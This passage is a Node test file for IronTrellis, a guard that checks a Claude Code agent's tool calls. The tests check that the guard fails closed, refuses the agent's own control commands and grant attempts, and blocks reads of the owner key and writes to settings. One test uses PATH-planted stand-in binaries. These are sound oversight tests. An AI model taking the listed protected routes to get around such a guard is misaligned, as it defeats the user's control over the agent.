test("ROUTE-LAUNCH-755 (MR-582 A), disposable Linux account: launch.sh starts the pinned launcher by absolute path with plugin claude-code PreToolUse --entry=plugin.v1 and passes its blocking answer through: exit 2, nothing on stdout, the launcher's own line, whole", { skip: launchRowsGate() }, () => {
  launchRow(({ root, setPin, launch }) => {
    setPin(launcherPackage(root, "blocking-hooks", HOOKS_PACKAGE, STAND_IN_SOURCE));
    const r = launch();
    assert.deepEqual({ status: r.status, stdout: r.stdout, stderr: r.stderr }, { status: 2, stdout: "", stderr: STAND_IN_LINE }, "the launcher's exit 2 and its own stderr, with nothing added by launch.sh");
  });
});

test("ROUTE-LAUNCH-764 (MR-582 A), disposable Linux account: a pinned launcher that is not in a bin folder of its package (bin2/) is never started: exit 2, nothing on stdout, the 166-byte account refusal (launch.sh line 122)", { skip: launchRowsGate() }, () => {
  launchRow(({ root, setPin, launch, control }) => {
    control();
    setPin(launcherPackage(root, "stray-hooks", HOOKS_PACKAGE, WOULD_ALLOW_SOURCE, "bin2"));
    const r = launch();
    assert.deepEqual({ status: r.status, stdout: r.stdout, stderr: r.stderr }, { status: 2, stdout: "", stderr: LAUNCH_ACCOUNT_REFUSAL }, "not in the hooks package's bin folder");
  });
});

test("ROUTE-LAUNCH-769 (MR-582 A), disposable Linux account: a pinned launcher by another name (bin/link.mjs) is never started: exit 2, nothing on stdout, the 166-byte account refusal (launch.sh line 122)", { skip: launchRowsGate() }, () => {
  launchRow(({ root, setPin, launch, control }) => {
    control();
    setPin(launcherPackage(root, "named-hooks", HOOKS_PACKAGE, WOULD_ALLOW_SOURCE, "bin", "link.mjs"));
    const r = launch();
    assert.deepEqual({ status: r.status, stdout: r.stdout, stderr: r.stderr }, { status: 2, stdout: "", stderr: LAUNCH_ACCOUNT_REFUSAL }, "not the launcher's name");
  });
});

test("ROUTE-LAUNCH-779 (MR-582 A), disposable Linux account: a launcher by the right name in another package is never started, and no tool is looked up on the caller's PATH: exit 2, nothing on stdout, the 163-byte HOOK_NO_ANSWER line (launch.sh line 129)", { skip: launchRowsGate() }, () => {
  launchRow(({ root, setPin, launch, control }) => {
    control();
    // Planted tools that work like the real ones (grep always "finds" the package) and leave a mark when used.
    const planted = join(root, "planted"), used = join(root, "planted-used"); mkdirSync(planted);
    writeFileSync(join(planted, "grep"), "#!/bin/sh\n: > " + JSON.stringify(used) + "\nexit 0\n"); chmodSync(join(planted, "grep"), 0o755);
    writeFileSync(join(planted, "dirname"), "#!/bin/sh\n: > " + JSON.stringify(used) + "\nexec /usr/bin/dirname \"$@\"\n"); chmodSync(join(planted, "dirname"), 0o755);
    setPin(launcherPackage(root, "other-package", "not-irontrellis", WOULD_ALLOW_SOURCE));
    const r = launch({ PATH: planted + ":/usr/bin:/bin" });
    assert.deepEqual({ status: r.status, stdout: r.stdout, stderr: r.stderr }, { status: 2, stdout: "", stderr: LAUNCH_NO_ANSWER }, "a launcher outside the hooks package is refused");
    assert.equal(existsSync(used), false, "no tool was looked up on the agent-reachable PATH");
  });
});

test("ROUTE-LAUNCH-789 (MR-582 A), disposable Linux account: with account.json present and no pin, a tool call fails closed: exit 2, nothing on stdout, the 166-byte account refusal (launch.sh line 109)", { skip: launchRowsGate() }, () => {
  launchRow(({ real, project, unpin, launch, control }) => {
    control();
    unpin();
    writeFileSync(join(project, "irontrellis-hook.json"), "{}");
    assert.equal(entryAt(join(real.guard, "plugin-runtime")), undefined, "the premise: no pin");
    const r = launch();
    assert.deepEqual({ status: r.status, stdout: r.stdout, stderr: r.stderr }, { status: 2, stdout: "", stderr: LAUNCH_ACCOUNT_REFUSAL }, "a configured project fails closed without the pin");
  });
});

// ---------------------------------------------------------------- MR-479: a session's route record is read strictly before it is replaced

test("MR-479 (named for Astra): a session's route record that could not be loaded is refused on the plugin route before it is replaced: PreToolUse denies, SessionStart answers the reason, the record is unchanged", { skip: orLinuxAccountSkip(droppedPluginRouteSkip(["plugin", "claude-code", "SessionStart"])) }, async (t) => { // MR-586 addendum 11 item 2: a plugin-route row: an F2 named skip, by the frozen route list, once the plugin route is no longer listed; the row's own skip comes before the Linux account skip
  // Red at 62a18e8c: the lenient read took an unloadable record as absent, so the "admitted under" check was skipped and the record
  // was replaced with the current route.
  const s = sandbox();
  s.init();
  const first = s.plugin("SessionStart", ev.start(s));
  assert.equal(first.code, 0, "premise: the session starts on the plugin route: " + first.stderr);
  const { routeSessionFile } = await import("../dist/paths.js");
  const record = routeSessionFile({ IRONTRELLIS_HOME: s.state }, "cc-1");
  assert.ok(existsSync(record), "premise: the plugin route wrote this session's route record");
  for (const [text, why] of [["not json\n", "it is not valid JSON"], [JSON.stringify({ version: "irontrellis-route-session/1", state: "undecided", project: s.project }) + "\n", "it is not a route session record"],
    // MR-480 item 3: a config that is present but not a path is refused, never read as "no config".
    [JSON.stringify({ version: "irontrellis-route-session/1", state: "plugin", project: s.project, config: 5 }) + "\n", "its config is not a path"],
    // MR-481 item 2: an invariant per route state: a plugin admission without its config is refused (the sticky check would be skipped).
    [JSON.stringify({ version: "irontrellis-route-session/1", state: "plugin", project: s.project }) + "\n", "it records a plugin admission without its config"]]) {
    writeFileSync(record, text, { mode: 0o600 });
    const reason = new RegExp("this session's route record .* could not be loaded \\(" + why + "\\); nothing was written: the session cannot be checked against the route it was admitted under");
    assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls" })), reason);
    const started = s.plugin("SessionStart", ev.start(s, "cc-1", "resume"));
    assert.match(started.stdout + started.stderr, reason, "SessionStart answers the reason");
    assert.equal(readFileSync(record, "utf8"), text, "the record is unchanged (62a18e8c: replaced with the current route)");
  }
  // A read that fails AFTER a successful lstat (in this process: a stand-in on openSync of the record, synced into the ESM exports).
  writeFileSync(record, JSON.stringify({ version: "irontrellis-route-session/1", state: "plugin", project: s.project }) + "\n", { mode: 0o600 });
  const before = readFileSync(record);
  const { pluginEvent } = await import("../dist/route.js");
  const fs = await import("node:fs"), { syncBuiltinESMExports } = await import("node:module");
  const real = fs.default.openSync; let hits = 0;
  fs.default.openSync = function (p, ...rest) { if (typeof p === "string" && resolve(p) === resolve(record)) { hits += 1; throw Object.assign(new Error("EACCES: stand-in"), { code: "EACCES", syscall: "open" }); } return real.call(this, p, ...rest); };
  syncBuiltinESMExports();
  let reply;
  try { reply = await pluginEvent("PreToolUse", ev.tool(s, "Bash", { command: "ls" }), { env: s.env, cwd: s.project }, async () => { throw new Error("forwarded: the record was not checked"); }); }
  finally { fs.default.openSync = real; syncBuiltinESMExports(); }
  assert.ok(hits > 0, "premise: the record's read met the stand-in after its lstat");
  assert.match(JSON.stringify(reply), /could not be loaded \(it cannot be opened \(EACCES\)\); nothing was written/);
  assert.deepEqual(readFileSync(record), before, "the record is unchanged");
});

test("MR-479 (named for Astra): on the HOOK route too, a session's route record that could not be loaded refuses the tool call (CONFIG_CHANGED) instead of skipping the sticky-config check; the record is unchanged", { skip: LINUX_ACCOUNT_SKIP }, async () => {
  // Red at 62a18e8c: hook.ts read the record leniently, so the sticky-config check was skipped (fail open) for an unloadable record.
  const s = sandbox();
  s.init();
  if (MAC) assert.equal(s.approve(), true, "the operator's approval stands in for the hook route's install (MR-586 addendum 9 (a))");
  else assert.equal(s.run(["install", "claude-code", "--write"]).code, 0, "install the hook route");
  const started = s.hook("SessionStart", ev.start(s, "cc-h"));
  assert.equal(started.code, 0, "premise: the session starts on the hook route: " + started.stderr);
  const { routeSessionFile } = await import("../dist/paths.js");
  const record = routeSessionFile({ IRONTRELLIS_HOME: s.state }, "cc-h");
  assert.ok(existsSync(record), "premise: the hook route wrote this session's route record");
  writeFileSync(record, "not json\n", { mode: 0o600 });
  assertDeny(s.hook("PreToolUse", ev.tool(s, "Bash", { command: "ls" }, "cc-h")), /this session's route record .* could not be loaded \(it is not valid JSON\): this call cannot be checked against the config the session was admitted under; fix the record or move it aside, or start a new session \(CONFIG_CHANGED\)/);
  assert.equal(readFileSync(record, "utf8"), "not json\n", "the record is unchanged");
});

test("MR-480 (Astra HIGH at ee58edb3, named): a session whose route record could not be loaded never fails open: with fail-open approved, a malformed tool event is refused (HOOK_INPUT_INVALID); in rc.4 it is refused the same way with the record loadable, because fail-open never covers an event that cannot be read (MR-545 addendum 06 H1; addendum 09 item 2)", { skip: LINUX_ACCOUNT_SKIP }, async () => {
  // Red at ee58edb3: failOpenForRoute read the record leniently, fell back to the route's config and answered its failOpen.
  const s = sandbox();
  s.init();
  const configFile = join(s.project, "irontrellis-hook.json");
  writeFileSync(configFile, JSON.stringify({ ...JSON.parse(readFileSync(configFile, "utf8")), failOpen: true }, null, 2) + "\n");
  if (MAC) assert.equal(s.approve({ failOpen: true }), true, "the operator approves the hook route with fail-open (MR-586 addendum 9 (a): the stand-in for install --fail-open)");
  else assert.equal(s.run(["install", "claude-code", "--write"]).code, 0, "install the hook route");
  assert.equal(s.hook("SessionStart", ev.start(s, "cc-fo")).code, 0, "premise: the session starts on the hook route");
  const { routeSessionFile } = await import("../dist/paths.js");
  const record = routeSessionFile({ IRONTRELLIS_HOME: s.state }, "cc-fo");
  assert.ok(existsSync(record), "premise: the hook route wrote this session's route record");
  const good = readFileSync(record, "utf8");
  const malformed = { session_id: "cc-fo", cwd: s.project, hook_event_name: "PreToolUse" }; // no tool_name: a malformed tool event
  const contrast = s.hook("PreToolUse", malformed);
  // rc.4 (MR-545 addendum 06 H1: an input refusal refuses regardless of failOpen; addendum 09 item 2: fail-open applies only to
  // tool calls, after all preflight, for the history-unavailable set; MR-586 addendum 12, Fable's classification of 5ff91542:
  // stricter than rc.3). An event that cannot be read is refused before the policy is looked at (src/hook.ts runAccountHook),
  // whatever the record: with fail-open approved AND the record loadable, the malformed event is refused, by its reason.
  if (MAC) assertDenyIs(contrast, INPUT_INVALID, "fail-open approved, the record loadable: the malformed event is refused (HOOK_INPUT_INVALID), not let through");
  else assert.notEqual(contrast.code, 2, "contrast: with the record loadable, failOpen applies (not denied): " + contrast.stderr); // a Windows host keeps the rc.3 selection (MR-545 addendum 01 F10)
  writeFileSync(record, "not json\n", { mode: 0o600 });
  if (MAC) assertDenyIs(s.hook("PreToolUse", malformed), INPUT_INVALID, "the record unloadable: the malformed event is denied");
  else assertDeny(s.hook("PreToolUse", malformed), /refused a malformed PreToolUse event/);
  assert.equal(readFileSync(record, "utf8"), "not json\n", "the record is unchanged");
  writeFileSync(record, good, { mode: 0o600 });
});

// ---------------------------------------------------------------- MR-473: launch.sh's path walk and Windows

test("MR-477 (2): a multibyte value crossing byte 200 is cut at a UTF-8 character boundary: the refusal and the notice stay valid UTF-8 JSON", { skip: WINDOWS ? false : LAUNCH_NO_COUNTERPART_CUT }, (t) => {
  // Red at fc9d587a: the C-locale awk cut at 200 BYTES split a character, so the notice's JSON was malformed UTF-8.
  const sh = launchSh(t);
  if (sh === undefined) return;
  assert.fail("not reached on a POSIX host: " + LAUNCH_NO_COUNTERPART_CUT);
});

test("MR-473 (1), rc.4: launch.sh reads no project folder, so nothing walks: a CLAUDE_PROJECT_DIR that is not an absolute path, is multibyte or is a drive-letter path changes no answer: the pinned launcher is started as without it, and with no pin every event gets launch.sh's own refusal", { skip: LAUNCH_SH_SKIP }, (t) => {
  // Red at 8f82ed66 (rc.3): configured() walked dirname from "proj" to "." and then "." forever. The rc.4 launch.sh has no walk and
  // reads no CLAUDE_PROJECT_DIR (ROUTE-LAUNCH-TEXTS-RC4 holds that to the script), so the rc.3 answers of this row (the refusal
  // that named the value, the notices, "nothing refused" for a project not set up, the config found in a parent folder) have no
  // rc.4 counterpart. What rc.4 answers, on a disposable Linux account (launchRow): the same bytes with and without the value,
  // every call bounded (a hang fails the row and names the call).
  const sh = launchSh(t);
  if (sh === undefined) return;
  launchRow(({ project, unpin, launch, control }) => {
    const e2 = String.fromCodePoint(0xe9), e3 = String.fromCodePoint(0x20ac), e4 = String.fromCodePoint(0x1f600);
    const values = ["proj", "./proj", "proj/sub", 'pro"j' + String.fromCharCode(92) + "x" + String.fromCharCode(9) + "z", "x".repeat(250) + "/" + String.fromCharCode(1), // the rc.3 values of this row
      "x" + e2.repeat(150), e3.repeat(100), "ab" + e4.repeat(60), // the multibyte values of MR-477 (2)
      "C:\\Users\\someone\\project", "c:/Users/someone/project", "D:"]; // the drive-letter values of MR-473 (3)
    const events = [["PreToolUse", undefined], ["SessionStart", JSON.stringify({ session_id: "route-launch", cwd: project, hook_event_name: "SessionStart", source: "startup" })], ["Stop", JSON.stringify({ session_id: "route-launch", cwd: project, hook_event_name: "Stop", stop_hook_active: false })]];
    const answer = (r) => ({ status: r.status, stdout: r.stdout, stderr: r.stderr });
    // The pinned stand-in launcher is started, and its answer passed on by launch.sh's rule for the event (exit 2 for PreToolUse; exit 1, a warning, for the others), whatever the value.
    control();
    for (const dir of [undefined, ...values]) for (const [event, input] of events)
      assert.deepEqual(answer(launch(dir === undefined ? {} : { CLAUDE_PROJECT_DIR: dir }, event, input)), { status: event === "PreToolUse" ? 2 : 1, stdout: "", stderr: standInLine(event) }, "pinned, " + event + ", CLAUDE_PROJECT_DIR " + JSON.stringify(dir));
    // No pin: launch.sh's own refusal for the event (its lines 6, 9 and 10), whatever the value.
    unpin();
    const own = { PreToolUse: [2, LAUNCH_ACCOUNT_REFUSAL], SessionStart: [1, LAUNCH_REINSTALL], Stop: [1, LAUNCH_PLUGIN_UNVERIFIED] };
    for (const dir of [undefined, ...values]) for (const [event, input] of events)
      assert.deepEqual(answer(launch(dir === undefined ? {} : { CLAUDE_PROJECT_DIR: dir }, event, input)), { status: own[event][0], stdout: "", stderr: own[event][1] }, "no pin, " + event + ", CLAUDE_PROJECT_DIR " + JSON.stringify(dir));
  });
});

test("MR-473 (3): the plugin route is not supported on Windows: launch.sh refuses guard events and gives the others a notice (Git Bash on a Windows host; in rc.4 a POSIX host has no such answer: launch.sh tells Windows by uname alone)", { skip: WINDOWS ? false : LAUNCH_NO_COUNTERPART_WINDOWS }, (t) => {
  // POSIX: a drive-letter project folder is Windows's, so the same refusal (and no path walk). Windows: launch.sh under Git Bash
  // (MINGW/MSYS/CYGWIN), asserted when Git Bash is there; without it the premise (no POSIX sh) is asserted instead.
  if (WINDOWS) {
    const { sh } = posixSh();
    if (sh === undefined) { assert.equal(pluginRoute(t, LAUNCH), undefined); return; }
    assertPluginRefusedOnWindows(sh, LAUNCH);
    return;
  }
  assert.fail("not reached on a POSIX host: " + LAUNCH_NO_COUNTERPART_WINDOWS);
});

// ---------------------------------------------------------------- the founder's live check 01 (post5-05)

test("live check 01, the bug: the plugin route never reports both routes; a settings hook does, worded by whether it is the verified entry", (t) => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    a.init();
    a.settings(join(a.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
    assertNoRecordStatus(a.run(["choose", "--status"]), true, "choose --status with the plugin enabled: the install line names --plugin");
    return;
  }
  const s = sandbox();
  s.init();
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+plugin/);
  // The plugin's own entry point (as launch.sh runs it) and the launcher itself: no both-routes warning.
  const start = s.plugin("SessionStart", ev.start(s));
  assert.equal(start.code, 0, start.stderr);
  assert.doesNotMatch(start.stdout + start.stderr, /also enabled/);
  assert.equal(s.run(["pin-runtime"]).code, 0);
  const minimal = { ...homeEnv(s.home), IRONTRELLIS_HOME: s.state, CLAUDE_PROJECT_DIR: s.project, PATH: "/usr/bin:/bin" };
  // MR-465: the launcher with a POSIX sh (on Windows without Git Bash, the premise is asserted instead).
  const sh = launchSh(t);
  if (sh !== undefined) {
    const launched = bounded(spawnSync(sh, [LAUNCH, "SessionStart"], { cwd: s.project, input: JSON.stringify(ev.start(s, "cc-2")), encoding: "utf8", env: minimal, timeout: LIMIT_MS }), "launch.sh SessionStart");
    assert.equal(launched.status, 0, launched.stderr);
    assert.doesNotMatch(launched.stdout + launched.stderr, /also enabled/);
  }
  // A settings hook that is not install's entry (here the command run directly) with the plugin enabled: both run the guard.
  const direct = s.hook("SessionStart", ev.start(s, "cc-3"));
  assert.match(direct.json.systemMessage, /IronTrellis plugin for Claude Code \(`irontrellis` in \/plugin\) is also enabled here, and this settings hook is not the entry `irontrellis-hook install claude-code --write` writes, so both run the guard/);
  assert.doesNotMatch(direct.json.systemMessage, /stepping aside/);
  // The verified hook route with the plugin enabled: the plugin steps aside, the hook says so.
  assert.equal(s.run(["install", "claude-code", "--write"]).code, 0);
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+both/);
  assert.match(s.hook("SessionStart", ev.start(s, "cc-4")).json.systemMessage, /IronTrellis plugin for Claude Code \(`irontrellis` in \/plugin\) is also enabled here; it is stepping aside, and this hook is the one guard/);
  // The plugin not enabled: no warning from either.
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: [] });
  assert.doesNotMatch(s.hook("SessionStart", ev.start(s, "cc-5")).stdout, /also enabled/);
});

test("live check 01: choose 1, 2 and 3 are the notice's choices (the user's, never the agent's); anything else is refused; choose 2 names no hook-route install", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    for (const [word, text] of [["1", CHOICE_REFUSED], ["2", CHOICE_2_REFUSED], ["3", CHOICE_REFUSED], ["--decline", CHOICE_REFUSED]]) assertChoiceRefused(a.run(["choose", word]), text, "choose " + word);
    assert.equal(existsSync(a.choiceFile), false, "no choice file was written");
    assert.equal(existsSync(join(a.project, "irontrellis-hook.json")), false, "choose 2 prepared no project");
    return;
  }
  const s = sandbox();
  const one = s.run(["choose", "1"]);
  assert.equal(one.code, 0, one.stderr);
  assert.match(one.stdout, /IronTrellis is off for /);
  assert.equal(JSON.parse(readFileSync(s.choiceFile, "utf8")).projects[s.project].choice, "declined");
  assert.equal(s.run(["choose", "--reset"]).code, 0);
  const three = s.run(["choose", "3"]);
  assert.equal(three.code, 0, three.stderr);
  assert.equal(JSON.parse(readFileSync(s.choiceFile, "utf8")).projects[s.project].choice, "use-hook");
  assert.match(s.plugin("SessionStart", ev.start(s)).json.systemMessage, /you chose the hook route, which is not set up yet\. Type these here with the `!` prefix/);
  for (const bad of [["choose", "4"], ["choose", "0"], ["choose", "constructor"], ["choose", "1", "--decline"], ["choose", "2", "--reset"], ["choose", "1", "2"]]) {
    const r = s.run(bad);
    assert.equal(r.code, 1, `${bad.join(" ")}: ${r.stdout}`);
  }
  // 2: init --agent claude-code here (the plugin route), then a new session.
  const two = s.run(["choose", "2"]);
  assert.equal(two.code, 0, two.stderr);
  assert.match(two.stdout, /^IronTrellis is set up here \(the plugin route\)\. Start a new Claude Code session in this project/);
  // The plugin route's next steps leave out the hook route's install (the coordinator, 2026-10-23); the grant hint stays.
  assert.doesNotMatch(two.stdout, /install claude-code/);
  assert.match(two.stdout, new RegExp(`next${PS}:\\n {2}irontrellis --history .* grant <id> --to claude-code --actions write-file`));
  // A plain init keeps it: the user may want the hook route.
  const plain = sandbox().run(["init", "--agent", "claude-code"]);
  assert.equal(plain.code, 0, plain.stderr);
  assert.match(plain.stdout, new RegExp(`next${PS}:\\n {2}irontrellis-hook install claude-code --write {8}# add the hooks to \\.claude\\/settings\\.json\\n {2}irontrellis --history `));
  assert.equal(existsSync(join(s.project, "irontrellis-hook.json")), true);
  assert.match(s.run(["choose", "--status"]).stdout, /route:\s+plugin/);
  assert.equal(s.run(["choose", "2"]).code, 1, "init refuses an existing config");
  // The help names them.
  assert.match(s.run(["--help"]).stdout, /irontrellis-hook choose 1 \| 2 \| 3 +the notice's choices: 1 = --decline, 2 = init --agent claude-code \(the plugin route\), 3 = --use-hook/);
});

test("post5-09: irontrellis-hook init ends with what to publish (the history id the config pins, the first owner key), also in --json", () => {
  const s = sandbox();
  const human = s.run(["init", "--agent", "claude-code"]);
  assert.equal(human.code, 0, human.stderr);
  const pinned = JSON.parse(readFileSync(join(s.project, "irontrellis-hook.json"), "utf8")).historyId;
  const block = new RegExp(`\\nPublish these where readers can check them independently of this file:\\n {2}history id {2}(0x[0-9a-f]{64})\\n {2}owner key {3}(0x[0-9a-f]{64})\\nA reader checks them with${PS}: irontrellis --history (\\S+) verify --expect-history-id (0x[0-9a-f]{64}) --expect-owner-key (0x[0-9a-f]{64})\\n$`).exec(human.stdout);
  assert.ok(block, human.stdout);
  assert.equal(block[1], pinned);
  assert.equal(block[4], pinned);
  assert.equal(block[5], block[2]);
  const again = sandbox().run(["init", "--agent", "claude-code", "--json"]);
  assert.equal(again.code, 0, again.stderr);
  const doc = JSON.parse(again.stdout);
  assert.match(doc.publish.historyId, /^0x[0-9a-f]{64}$/);
  assert.equal(doc.publish.ownerKeys.length, 1);
  assert.match(doc.publish.ownerKeys[0], /^0x[0-9a-f]{64}$/);
});

test("live check 01: IronTrellis's own skill is not referred to the user (exact name); another skill is as the policy says", { skip: LINUX_ACCOUNT_SKIP }, () => {
  const s = guarded();
  const own = s.call("Skill", { skill: "irontrellis:irontrellis-handover" });
  assert.equal(own.code, 0, own.stderr);
  assert.equal(own.stdout, "", "no decision: the host's own permissions apply");
  assert.match(own.stderr, /irontrellis:irontrellis-handover is IronTrellis's own skill; not checked/);
  for (const skill of ["other:irontrellis-handover", "irontrellis:irontrellis-handover-x", "irontrellis-handover", "Irontrellis:irontrellis-handover"]) {
    const r = s.call("Skill", { skill });
    assert.equal(decision(r), "ask", `${skill}: ${r.stdout}`);
    assert.match(r.json.hookSpecificOutput.permissionDecisionReason, /no policy rule matches tool "Skill"/);
  }
  assert.equal(decision(s.call("Skill", { skill: ["irontrellis:irontrellis-handover"] })), "ask", "not a string: not the own skill");
});

test("live check 01: statusline prints one line for Claude Code's statusLine: not set up, declined, guarded by the plugin or the hook route", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    assertUnverifiedLine(a.run(["statusline"]), "statusline, nothing set up");
    assertChoiceRefused(a.run(["choose", "1"]), CHOICE_REFUSED, "choose 1");
    assertUnverifiedLine(a.run(["statusline"]), "statusline after the refused choice");
    return;
  }
  const s = sandbox();
  const line = (stdin = "", extra) => { const r = s.run(["statusline"], { stdin, extra }); assert.equal(r.code, 0, r.stderr); return r.stdout; };
  assert.equal(line(), "IronTrellis: not set up\n");
  assert.equal(s.run(["choose", "1"]).code, 0);
  assert.equal(line(), "IronTrellis: declined for this project\n");
  assert.equal(s.run(["choose", "3"]).code, 0);
  assert.equal(line(), "IronTrellis: not set up (hook route chosen)\n");
  assert.equal(s.run(["choose", "--reset"]).code, 0);
  s.init();
  assert.equal(line(), "IronTrellis: set up, but not guarded (enable the IronTrellis plugin, or install the hook)\n");
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
  assert.equal(line(), "IronTrellis: guarded (plugin route)\n");
  assert.equal(s.run(["install", "claude-code", "--write"]).code, 0);
  assert.equal(line(), "IronTrellis: guarded (hook route; the plugin steps aside)\n");
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: [] });
  assert.equal(line(), "IronTrellis: guarded (hook route)\n");
  // Claude Code's statusLine JSON names the project: another, unset project reads as not set up.
  const other = join(s.root, "other"); mkdirSync(other);
  assert.equal(line(JSON.stringify({ session_id: "x", cwd: other, workspace: { current_dir: other, project_dir: other } }), { CLAUDE_PROJECT_DIR: "" }), "IronTrellis: not set up\n");
  assert.equal(line(JSON.stringify({ cwd: s.project }), { CLAUDE_PROJECT_DIR: "" }), "IronTrellis: guarded (hook route)\n");
  assert.equal(line("not json"), "IronTrellis: guarded (hook route)\n", "unreadable input: the working directory's project");
  // The agent may read it: statusline is not a control command.
  const g = guarded();
  assert.doesNotMatch(g.call("Bash", { command: "irontrellis-hook statusline" }).stdout, /deny/);
});

test("live check 01 and BRAND-001: a refusal says IronTrellis · DENY, then the plain fact: grant denials, protected calls, a guard that cannot check (exit 2), the plugin's choice refusals", { skip: LINUX_ACCOUNT_SKIP }, () => {
  const s = guarded("write-file");
  const shell = s.call("Bash", { command: "ls" });
  assertDeny(shell, /^IronTrellis · DENY: claude-code may not run shell commands in project \([A-Z_]+; .*run-shell on repo:.*; head \d+\)$/);
  assertDeny(s.call("Write", { file_path: join(s.project, ".claude", "settings.json"), content: "{}" }), /^IronTrellis · DENY: protected: .*\(PROTECTED_PATH\)$/);
  // A tool event the guard cannot read: exit 2, and the text starts with "IronTrellis denied:".
  const unreadable = s.run(["claude-code", "PreToolUse"], { stdin: "not json", extra: s.extra });
  assert.equal(unreadable.code, 2);
  assert.match(unreadable.stderr, /^\nIronTrellis · DENY: /, "the text starts with the deny label");
  if (MAC) assertDenyIs(unreadable, INPUT_INVALID, "a tool event that is not JSON (the rc.4 wording, MR-586 addendum 9 (a))");
  else assert.match(unreadable.stderr, /^\nIronTrellis · DENY: stdin is not JSON \(PreToolUse\)/);
  // A non-blocking error is not called a denial.
  const stop = s.run(["claude-code", "Stop"], { stdin: "not json", extra: s.extra });
  assert.notEqual(stop.code, 2);
  assert.doesNotMatch(stop.stderr, /denied/);
  if (MAC) { assert.equal(stop.code, 1, "a Stop that is not JSON: exit 1"); assert.equal(stop.stderr, "irontrellis-hook: " + INPUT_INVALID + "\n", "and the plain error, no DENY"); assert.doesNotMatch(stop.stderr, /DENY/, "not called a denial"); }
});

test("item 4 (the coordinator's GO for proposal A): every Claude Code deny source exits 2, the reason on stderr and nothing on stdout, on both routes; none exits 0", { skip: LINUX_ACCOUNT_SKIP }, async (t) => {
  const seen = [];
  const check = (label, r) => {
    seen.push(label);
    assert.equal(r.code, 2, `${label}: exit ${r.code} ${r.stdout}${r.stderr}`);
    assert.equal(r.stdout, "", `${label}: stdout`);
    assert.match(r.stderr, /^\nIronTrellis · DENY: /, label);
  };
  // Not set up: the choice and setup refusals (the plugin route; there is no settings hook without a config).
  const u = sandbox();
  const notSetUp = () => {
    check("choice: choose 1", u.plugin("PreToolUse", ev.tool(u, "Bash", { command: "irontrellis-hook choose 1" })));
    check("choice: init", u.plugin("PreToolUse", ev.tool(u, "Bash", { command: "irontrellis-hook init --agent claude-code" })));
    check("choice: the choice file", u.plugin("PreToolUse", ev.tool(u, "Write", { file_path: u.choiceFile, content: "{}" })));
    check("setup: an irontrellis-hook.json", u.plugin("PreToolUse", ev.tool(u, "Write", { file_path: join(u.project, "irontrellis-hook.json"), content: "{}" })));
  };
  // Guarded (write-file granted, run-shell not): both routes.
  const s = sandbox();
  s.init("write-file");
  const plugin = ["plugin", (p) => s.plugin("PreToolUse", p)], hook = ["hook", (p) => s.hook("PreToolUse", p)];
  const never = ([route, call]) => check(`${route}: the session was never started`, call(ev.tool(s, "Bash", { command: "ls" }, `never-${route}`)));
  let n = 0;
  const walk = ([route, call], session = "cc-1") => {
    const at = (tool, input) => call(ev.tool(s, tool, input, session, `toolu_walk${++n}`));
    check(`${route}: the policy (no run-shell grant)`, at("Bash", { command: "ls" }));
    check(`${route}: protective, the config`, at("Write", { file_path: join(s.project, "irontrellis-hook.json"), content: "{}" }));
    check(`${route}: protective, a control command`, at("Bash", { command: "irontrellis grant g --to x" }));
    check(`${route}: protective, setting IronTrellis up`, at("Bash", { command: "irontrellis-hook pin-runtime" }));
    check(`${route}: protective, Claude Code's settings`, at("Write", { file_path: join(s.project, ".claude", "settings.json"), content: "{}" }));
    check(`${route}: protective, the owner key`, at("Read", { file_path: `${historyOf(s)}.owner-key.json` }));
  };
  // A PreToolUse the guard cannot read is a refusal too (a blocking error).
  const unreadable = (route) => check(route + ": unreadable", s.run([...(route === "plugin" ? ["plugin"] : []), "claude-code", "PreToolUse"], { stdin: "not json" }));
  // The route-session check: the config this session was admitted under is gone.
  const gone = (session = "cc-1") => {
    const config = join(s.project, "irontrellis-hook.json"), aside = join(s.root, "aside.json");
    renameSync(config, aside);
    check("plugin: the admitted route's config is gone", s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls" }, session, "toolu_walk_gone")));
    renameSync(aside, config);
  };
  // ask, allow and defer stay JSON at exit 0 (or no output): an unmapped tool is still an ask.
  const stillAsks = () => { const ask = s.hook("PreToolUse", ev.tool(s, "Deploy", { target: "prod" }, "cc-1", "toolu_walk_ask")); assert.equal(ask.code, 0); assert.equal(decision(ask), "ask"); };
  if (!MAC) { // the rc.3 body (a Windows host), in its order: 4 + 2 + 12 + 2 + 1 sources on the two routes
    notSetUp();
    never(plugin); never(hook);
    s.plugin("SessionStart", ev.start(s));
    walk(plugin); walk(hook);
    unreadable("hook"); unreadable("plugin");
    gone();
    // The read-only history and the clock refusals are walked in hook.test.mjs (exit 2 asserted there); the helper above
    // (claudeDeny) also fails any Claude Code deny anywhere in these files that comes back as JSON.
    assert.equal(seen.length, 21);
    stillAsks();
    return;
  }
  // rc.4 on macOS (MR-586 addendum 12, Fable's classification of dfac7f84): the test account holds a hook-route record, so the
  // deny sources are walked on the HOOK route, where the session is started: 8 of the 21 (1 never started, 6 walked, 1
  // unreadable). The other 13 are the plugin route's (4 not set up, 1 never started, 6 walked, 1 unreadable, 1 config gone):
  // the named subtest below.
  never(hook);
  assert.equal(s.hook("SessionStart", ev.start(s)).code, 0, "the session starts on the hook route");
  walk(hook);
  unreadable("hook");
  assert.deepEqual(seen, ["hook: the session was never started", "hook: the policy (no run-shell grant)", "hook: protective, the config", "hook: protective, a control command", "hook: protective, setting IronTrellis up",
    "hook: protective, Claude Code's settings", "hook: protective, the owner key", "hook: unreadable"], "the hook route's eight deny sources, each exit 2 with its reason on stderr and nothing on stdout");
  stillAsks();
  await t.test(PLUGIN_PART, { skip: droppedPluginRouteSkip(["plugin", "claude-code", "PreToolUse"]) }, () => {
    const started = s.plugin("SessionStart", ev.start(s, "cc-p"));
